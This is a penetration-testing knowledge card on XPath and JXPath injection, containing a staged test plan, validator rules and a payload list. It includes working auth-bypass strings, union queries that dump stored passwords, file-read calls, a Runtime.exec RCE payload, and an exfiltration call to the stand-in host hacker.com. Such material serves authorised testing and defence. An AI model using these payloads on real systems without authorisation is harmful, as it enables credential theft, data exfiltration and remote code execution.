# XPath Injection

`pentesting-web/xpath-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xpath-injection.md)

> User input concatenated into XPath/XQuery queries over XML lets an attacker bypass authentication, dump the entire XML datastore node-by-node, read files, and in Apache Commons JXPath contexts call Java methods for RCE.

## Fire when you see (fingerprints)
- Login/search forms backed by XML user stores (data.xml, users.xml) rather than SQL
- Query shapes like string(//user[name/text()='X' and password/text()='Y']/account/text())
- PHP code building XPath from $_POST (e.g. /usuarios/usuario[cuenta="..." and passwd="..."])
- App errors referencing XPath, XMLDOM, SelectionLanguage, or XQuery/XPath 2.0 evaluators
- GeoTools/GeoServer stacks (JXPath property-name evaluation) or any Apache Commons JXPath usage
- True/false differential responses when injecting ' or '1'='1 into auth fields


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a real XPath evaluator in the path — a login/search backed by an XML user store (`data.xml`/`users.xml`), query shapes like `string(//user[...])`, errors naming XPath/XMLDOM/SelectionLanguage/XQuery, OR a GeoTools/GeoServer/Apache-Commons-JXPath (Java) stack; plus a true/false differential on `' or '1'='1` in auth · *expect:* one of these observables · *→* pass: P1 · fail: auth/search is SQL/GraphQL-backed, no XPath engine → class not present, stop.
- [P0.2] controlled attacker+victim accounts; proxy on; baseline the auth/search request clean.

**P1 · Surface mapping**
- [P1.1] Auth/login — the primary login endpoint, any secondary/external login, and SSO sign-in routes, plus any legacy login that could be backed by an XML store rather than SQL: the classic tautology-bypass surface.
- [P1.2] Search/config lookups over XML + JXPath — a product/catalog search endpoint, a category/slug lookup, an i18n message-bundle (messages.json) origin; and any JXPath property-name evaluation on a Java backend across the target's staff/admin and sibling corporate hosts (GeoServer-class CVE-2024-36401).

**P2 · Detection probes**
- [P2.1] *do:* OR-tautology into username/password — `' or '1'='1`, `" or "1"="1`, `' or ''='`; AND binds first so also try `' or true() or '` (Payloads) · *expect:* auth bypass / login without valid creds · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* inject a lone `'` or `]` / bracket into the field · *expect:* XPath syntax error (message naming XPath/XMLDOM/XQuery) or a node-count change vs baseline · *→* pass: confirmed XPath sink, P3 · fail: P2.3.
- [P2.3] *do:* JXPath only (if P0 showed a Java/Commons-JXPath stack) — probe `java.lang.System.getProperty('java.version')` for a harmless property echo, or `java.lang.Thread.sleep(5000)` for a timing signal · *expect:* property value reflected, or a clean ~5s delay vs instant baseline · floor: a single low-value timing probe, not volume · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic boolean — one request with a TRUE predicate vs one with FALSE, single variable changed (`' or string-length(...)=N or ''='` from Payloads) · *expect:* two stable, repeatably different responses (hit vs miss oracle) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* auth bypass → pin a chosen account by name (`admin' or '1'='2`, Payloads) · *expect:* you are returned/logged into the pinned identity · floor: prove account-selection across your OWN two test accounts; never log into a real user · *→* pass: P4.2.
- [P4.2] *do:* blind structure recovery — `count(/*)`, `name(/*[1])`, then char-by-char `substring()`/`string-to-codepoints` bisect (Payloads) · *expect:* schema + node names recovered deterministically · *→* pass: P4.3.
- [P4.3] *do:* in-band union dump of ONE record (`') or 1=1] | //user/password[('')=('`, Payloads) · *expect:* one credential pair returned, proving full-store reach · floor: STOP at one redacted record — one proves access; do not dump the store · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] ride to ceiling by the capability present: file read `doc('file://...')` / `unparsed-text('file:///etc/hostname')` against a benign host file; OOB exfil `doc(concat('http://COLLAB/',RESULTS))` with a benign token when in-band is blind; JXPath `exec(java.lang.Runtime.getRuntime(),'id')` → RCE proven with `id`/`whoami` output ONLY. Chains: → `xml-injection.md` if input lands in a document not a query; → `xslt-server-side-injection` if you control a stylesheet. floor: benign markers only, no store-wide dump, no sensitive-file read beyond an existence proof (scope: no exfiltration).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + tautology request + the TRUE/FALSE oracle pair + before/after + the single redacted record (or benign `id` output for JXPath) + raw req/resp + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling: auth bypass → High; a blind boolean oracle alone → Medium until a record or RCE is shown; JXPath RCE → Critical with a benign marker only.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "login is SQL-backed, `' or '1'='1` a no-op → XPath refuted on auth"; "JXPath property echo confirmed on <host>") + evidence ref to this card's `## Live results` and engagement memory. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator sends a TRUE-predicate request vs a FALSE-predicate request with a single variable changed and observes two stable, repeatably different responses (hit vs miss) over repeats — the boolean oracle itself is the signal, never pulling the store out. Rungs specialise: auth-bypass → an OR-tautology returns/pins a chosen identity across the operator's OWN two test accounts; JXPath (Java / Commons-JXPath only) → a benign read-only `id`/`whoami` output, or a clean ~5s `Thread.sleep(5000)` timing delta vs an instant baseline; file-read → a benign sentinel file (`/etc/hostname` via `unparsed-text()`/`doc()`) returned verbatim; blind in-band → a unique-token OOB callback `doc(concat('http://COLLAB/',token))`.
- **Success shapes:** OR-tautology auth bypass (`' or '1'='1`, `" or "1"="1`, `' or ''='`; AND binds first → `' or true() or '`); account-pin (`admin' or '1'='2`); a lone quote/bracket → an XPath syntax error (naming XPath/XMLDOM/SelectionLanguage/XQuery) or a node-count change; null-byte predicate truncation (`' or 1]%00`); boolean blind (`string-length(...)=N`, `substring(...)="a"`, `string-to-codepoints` bisect); schema recovery (`count(/*)`, `name(/*[1])`); in-band union dump of ONE record (`') or 1=1] | //user/password[('')=('`); file read `doc('file://…')` / XPath-2.0 `unparsed-text('file:///etc/hostname')` (host-restrictable, breaks on XML-invalid chars); OOB `doc(concat('http://COLLAB/',RESULTS))` / `doc-available()` (invert with `not(...)`); JXPath `exec(java.lang.Runtime.getRuntime(),'id')` only where Commons-JXPath extension functions are reachable (GeoServer/GeoTools CVE-2024-36401 class). A patched/restricted evaluator rejecting `exec()` or `unparsed-text()` while basic predicates remain injectable is NOT a negative for the boolean rung.
- **Benign proof (floor):** bounded boolean/timing probes only — STOP at ONE redacted record (one proves full-store reach; do not dump); a single low-value timing probe, not volume; account-pin across your OWN two accounts, never a real user; file-read = one benign non-secret host file as an existence proof (scope: no exfiltration); JXPath RCE = `id`/`whoami` output only, never destructive.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: auth bypass → High; a blind boolean oracle alone (no record, no exec) → Medium until a record or RCE is shown; a planted-sentinel / one-record store read → High; JXPath RCE (benign marker) → Critical.
- **Fallback:** clean deterministic oracle (stable TRUE/FALSE boolean over repeats; `id`/`Thread.sleep` for JXPath; sentinel file for read; OOB token for blind).

**Dedup:** per-input · key = each XPath sink {host + route-template + the injected field} — each injectable parameter needs its own query-parameterisation fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject OR tautologies into username/password: ' or '1'='1 , " or "1"="1 , ' or ''=' and watch for auth bypass
- Submit ' or 1]%00 (null injection) and observe parse truncation behavior
- Insert a single quote/bracket and look for XPath syntax errors or node-count changes
- Boolean blind: ' or string-length(//user[position()=1]/child::node()[position()=1])=4 or ''=' and diff responses
- Timing/error oracle with ... and ( if ($employee/role=2) then error() else 0 ) — error() aborts query
- For JXPath: probe java.lang.System.getProperty('java.version') for a harmless property result or java.lang.Thread.sleep(5000) for a timing signal


## Exploitation
- Authentication bypass via OR tautology in one or both fields (AND is evaluated first — use ' or true() or ')
- Account selection by name: admin' or '1'='2 to pin the returned account
- String extraction / data dump by injecting union-like node unions: ') or 1=1] | //user/password[('')=(' to pull all names+passwords, ')] | //user/*[3] | a[(' for every password
- Schema/structure recovery blind via count(/*), count(/*[1]/*), name(/*[1]), string-to-codepoints(substring(name(...),1,1))
- Blind char-by-char extraction with substring()+comparison or codepoints-to-string, bisecting code points
- File read: doc('file://protected/secret.xml') (XML only); XPath 2.0+ unparsed-text('file:///etc/hostname') and unparsed-text-available() for non-XML text
- Apache Commons JXPath extension functions: call Java constructors/static/instance methods — exec(java.lang.Runtime.getRuntime(),'id') for command execution (GeoServer/GeoTools CVE-2024-36401 class)


## Escalation
- Auth bypass -> admin account selection -> full credential table extraction
- Blind boolean -> full XML document dump including passwords
- JXPath method-call injection -> RCE via Runtime.exec
- OOB schema/data exfil with doc(concat('http://hacker.com/oob/', RESULTS)) / doc-available() when in-band output is blind


## Bypasses
- Null-byte injection ' or 1]%00 to truncate trailing predicate
- AND-first operator precedence handled by wrapping payload in ' or ... or '
- Quote-balancing via | union syntax ')] | //node()[('')=(' when output only echoes matched strings
- not(doc-available(...)) to invert OOB boolean when needed


## Payloads
```
' or '1'='1
admin' or '1'='2
' or 1]%00
') or 1=1] | //user/password[('')=('
'or position()=2 or'
' or substring((//user[position()=1]/child::node()[position()=1]),1,1)="a" or ''='
doc(concat("http://hacker.com/oob/", /Employees/Employee[1]/username))
unparsed-text('file:///etc/hostname')
exec(java.lang.Runtime.getRuntime(), 'id')
```


## Tools
- xcat
- xxxpwn
- xxxpwn_smart
- xpath-blind-explorer
- XmlChor


## Notes
- doc() needs parseable XML; unparsed-text() reads raw text but can be host-restricted and breaks on chars invalid in XML
- JXPath method calls are NOT a feature of ordinary XPath evaluators — only test when input reaches a JXPath expression
- IE 5-9 index first node as [0]; set SelectionLanguage=XPath


## Related
- xml-injection.md (if input lands in an XML document not an XPath query)
- xslt-server-side-injection (attacker controls stylesheet)
- GeoServer CVE-2024-36401 JXPath RCE

